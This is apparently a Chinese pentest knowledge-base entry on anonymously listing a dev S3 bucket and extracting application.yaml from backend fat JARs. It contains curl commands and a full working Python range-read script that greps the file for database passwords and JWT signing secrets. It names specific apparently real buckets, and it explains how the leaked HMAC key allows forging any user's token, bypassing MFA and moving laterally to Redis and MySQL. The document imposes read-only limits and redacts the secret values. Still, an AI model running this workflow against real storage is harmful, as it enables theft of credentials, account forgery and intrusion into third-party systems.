# S3 dev 桶匿名列举 → 后端 fat JAR → application.yaml 明文密钥/口令

## 适用面与前置条件
- 对象存储桶（AWS S3 / S3 兼容）里放了后端部署制品：`*.jar`、`*.zip`、Docker 构建产物。
- 桶策略缺陷二选一：匿名 `s3:ListBucket` 开放；或 ListBucket 拒绝但对象是 public-read ACL。
- 无需任何 AWS AK/SK/临时凭证、无需签名、无需 Cookie。公网可达 S3 endpoint 即可。

## 步骤 1：匿名列桶（拿对象名）
```bash
curl -sS "https://<BUCKET>.s3.<REGION>.amazonaws.com/?list-type=2&max-keys=1000" | head -100
# path-style 备选（自定义域/加速端点不通时）
curl -sS "https://s3.<REGION>.amazonaws.com/<BUCKET>?list-type=2&max-keys=1000"
```
判据：HTTP 200 + `<ListBucketResult>`，内含 `<Name>/<Key>/<Size>`。
`<IsTruncated>true</IsTruncated>` 时带 `continuation-token` 翻页（V1 用 `marker`）。

实测样本（脱敏）：
```
HTTP/1.1 200 OK
Content-Type: application/xml
<ListBucketResult><Name>noahex-dev</Name><KeyCount>2</KeyCount>
  <Key>backend/jar/gateway-manage-1.0.0.jar</Key>
  <Key>backend/jar/spot-matcher-impl-1.0.0.jar</Key>
</ListBucketResult>
```

## 步骤 2：对象匿名可读（列桶被禁也必须试）
```bash
curl -sSI "https://<BUCKET>.s3.<REGION>.amazonaws.com/backend/jar/gateway-manage-1.0.0.jar"
# 200 + Content-Type: application/java-archive + Content-Length: 97166564 → 可读
curl -sS -r 0-1023 -o /dev/null -w '%{http_code} %{size_download}\n' \
  "https://<BUCKET>.s3.<REGION>.amazonaws.com/backend/jar/spot-matcher-impl-1.0.0.jar"
```
- 同一运营方常见"兄弟桶"：一个桶 ListBucket 200、另一个 403 但同路径对象 200（自有构建，字节数略不同）。**不要因为列桶 403 就放弃。**
- 阴性对照：对 8~10 个猜测的不存在 key（如 `backend/uaa-1.0.0.jar`）发同样 Range 请求，应全部 403；这样才能排除"任意键可读/端点其实是静态回退"的假阳性。

## 步骤 3：只读 zip 中央目录，取出 application.yaml（避免下载 100~200MB）
```bash
python s3_anon_jar_config_extract.py --bucket <BUCKET> --region <REGION>
python s3_anon_jar_config_extract.py --url https://<BUCKET>.s3.<REGION>.amazonaws.com/backend/jar/gateway-manage-1.0.0.jar
```
脚本（Range 读 EOCD → 中央目录 → 按 local header 偏移取单个 deflate 流，zip64/异常时 `--full` 退化整包）：

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""S3 匿名读 + fat JAR 内 application.yaml 提取（优先 Range 只读，不落全量）"""
import argparse, io, re, struct, zlib
import requests, urllib3
urllib3.disable_warnings()

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36")
S = requests.Session()
S.trust_env = False  # 不走本机系统代理

def url_of(bucket, region):
    return f"https://{bucket}.s3.{region}.amazonaws.com"

def list_bucket(base, max_keys=1000):
    r = S.get(base + "/", params={"list-type": "2", "max-keys": max_keys},
              headers={"User-Agent": UA}, timeout=30, verify=False)
    keys = re.findall(r"<Key>(.*?)</Key>", r.text)
    print(f"[list] {r.status_code} {len(r.content)}B keys={len(keys)}")
    for k in keys:
        print("  key:", k)
    return r.status_code == 200 and "<ListBucketResult" in r.text, keys

def rget(url, start, end):
    r = S.get(url, headers={"User-Agent": UA, "Range": f"bytes={start}-{end}"},
              timeout=120, verify=False)
    if r.status_code not in (200, 206):
        raise RuntimeError(f"range {start}-{end} -> {r.status_code} {r.text[:200]}")
    return r.content

def member_range(url, member):
    size = int(S.head(url, headers={"User-Agent": UA}, timeout=30,
                      verify=False).headers["Content-Length"])
    tail = rget(url, max(0, size - (1 << 20)), size - 1)
    i = tail.rfind(b"PK\x05\x06")
    if i < 0:
        raise RuntimeError("EOCD not found, use --full")
    cd_size, cd_off = struct.unpack_from("<II", tail, i + 12)
    if cd_off == 0xFFFFFFFF or cd_size == 0xFFFFFFFF:
        raise RuntimeError("zip64 central directory, use --full")
    cd = rget(url, cd_off, cd_off + cd_size - 1)
    p = 0
    while p + 46 <= len(cd) and cd[p:p + 4] == b"PK\x01\x02":
        method, = struct.unpack_from("<H", cd, p + 10)
        csize, = struct.unpack_from("<I", cd, p + 20)
        nlen, elen, clen = struct.unpack_from("<HHH", cd, p + 28)
        lho, = struct.unpack_from("<I", cd, p + 42)
        name = cd[p + 46:p + 46 + nlen].decode("utf-8", "replace")
        if name == member:
            lh = rget(url, lho, lho + 29)
            lnlen, lelen = struct.unpack_from("<HH", lh, 26)
            d0 = lho + 30 + lnlen + lelen
            raw = rget(url, d0, d0 + csize - 1)
            return raw if method == 0 else zlib.decompress(raw, -15)
        p += 46 + nlen + elen + clen
    raise KeyError(member)

def member_full(url, member):
    import zipfile
    b = S.get(url, headers={"User-Agent": UA}, timeout=300, verify=False).content
    with zipfile.ZipFile(io.BytesIO(b)) as z:
        return z.read(member)

if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("--bucket")
    ap.add_argument("--region", default="ap-northeast-1")
    ap.add_argument("--url")
    ap.add_argument("--member", default="BOOT-INF/classes/application.yaml")
    ap.add_argument("--full", action="store_true")
    a = ap.parse_args()
    base = url_of(a.bucket, a.region) if a.bucket else None
    if base:
        ok, _ = list_bucket(base)
        if not ok:
            print("[!] ListBucket denied -> 仍可直接试对象 GET（public-read ACL）")
    url = a.url or (base + "/" + input("object key: "))
    data = member_full(url, a.member) if a.full else member_range(url, a.member)
    print("=" * 60)
    for line in data.decode("utf-8", "replace").splitlines():
        if re.search(r"secret|password|nodes|uri|jdbc|username|public-key", line, re.I):
            print(line)
```

全量下载时的等价命令：
```bash
curl -sS -o gw.jar "https://<BUCKET>.s3.<REGION>.amazonaws.com/backend/jar/gateway-manage-1.0.0.jar"
unzip -l gw.jar | grep -E "application\.(yaml|yml|properties)$"
unzip -p gw.jar BOOT-INF/classes/application.yaml | grep -nE "secret|password|nodes|uri|jdbc|username"
```

## 步骤 4：判据 —— 配置里该出现什么
命中的 yaml 结构（**真实值一律脱敏**，仅保留字段名与用途）：
```yaml
spring:
  redis:
    cluster:
      nodes: 183.162.232.75:7000
    password: <REDACTED:20>          # Redis 集群口令
  datasource:
    url: jdbc:mysql://localhost:3306/spot?allowMultiQueries=true
    username: admin
    password: <REDACTED:28>          # MySQL 口令
  data:
    mongodb:
      uri: mongodb+srv://admin:<REDACTED>@cluster0.nnduf.mongodb.net/spot?retryWrites=true&w=majority
define:
  access-token:
    secret: '<REDACTED:32>'          # HMAC256 签名密钥（用户 token）
  temporary-token:
    secret: '<REDACTED:32>'          # HMAC256 签名密钥（临时 token / mfa-id）
auth-jwt-public-key: 'MIGfMA0GCSqGSIb3DQEBAQUAA4GNADCBiQKBgQC...'   # 1024-bit RSA 公钥，非机密
```
判据链：
1. application.yaml 里出现 `secret` / `password` / `jdbc:` / `mongodb+srv://` 且是字面量（非 `${ENV}` 占位）→ 配置泄露成立。
2. **证明密钥在用**（提升到 high）：`strings`/反编译 `*GatewayFilterFactory.class`，若字符串表同时含 `Algorithm.HMAC256`、`${define.access-token.secret}` / `${define.temporary-token.secret}`、`JWTVerifier.verify`、`JWTPayloadDict`(USER_ID/USER_NAME)、下游头 `sys-user-id` —— 说明该 secret 就是网关令牌签发/验签密钥，持有者可离线伪造任意用户 token，或伪造 `mfa-id` 绕过 MFA。
3. 影响面：同一批制品还会带出兄弟服务的连接串；口令可用于横向到 Redis/MySQL（是否可用需另行单发只读验证，见 KB「凭据复用验证 vs 爆破的边界」）。

## 步骤 5：纪律与边界
- 全程只读：只有 `GET`/`HEAD`/`Range`，不写桶、不 SET/DEL Redis、不连库跑查询、不做全键遍历。
- 限速 ≥3s/请求；不要为拿一个 yaml 反复整包下载。
- 拿到口令后按"实证凭据复用"纪律只做 1~2 次只读验证，失败即记负面情报，不要转爆破。
- 报告里口令/密钥脱敏，原文只留取证产物路径。

## 常见失败原因
| 现象 | 判断 |
|---|---|
| 404 NoSuchBucket | region 或桶名错，先换区域端点再下结论 |
| 403 AccessDenied（ListBucket） | 桶策略已收紧；仍可对已知 key 试对象级 GET |
| 403 on object + 已知 key | 对象 ACL 私有，收手 |
| 200 但无 `<ListBucketResult>` | 命中静态站/SPA 回退，**不是**可列举（典型假阳性） |
| 不存在的 key 也 200 | 端点静态回退或自定义错误页，需换判据 |
| `EOCD not found` / `cd_off=0xFFFFFFFF` | zip64，改 `--full` 整包下载再解 |
| yaml 全是 `${...}` 占位 | 配置已外置到 KMS/环境变量，本条不成立 |

## 关联
- 同任务的生产桶匿名列举（bitradex-prod-public / noahex-prod-public，用户日志包与运营导出公开化）：见 KB `www.bitradex.ai-生产-s3-桶-bitradex-prod-public-noahex-prod-pub`。
- 下载子域匿名列桶（安装包清单 / iOS manifest）：见 KB `s3-download-subdomain-anon-listbucket-ipa-manifest-ip-leak`。
- 口令复用验证纪律：见 KB `凭据复用验证-vs-爆破的边界-拿到实证口令后-同集群各试-1-2-次的正确打法`。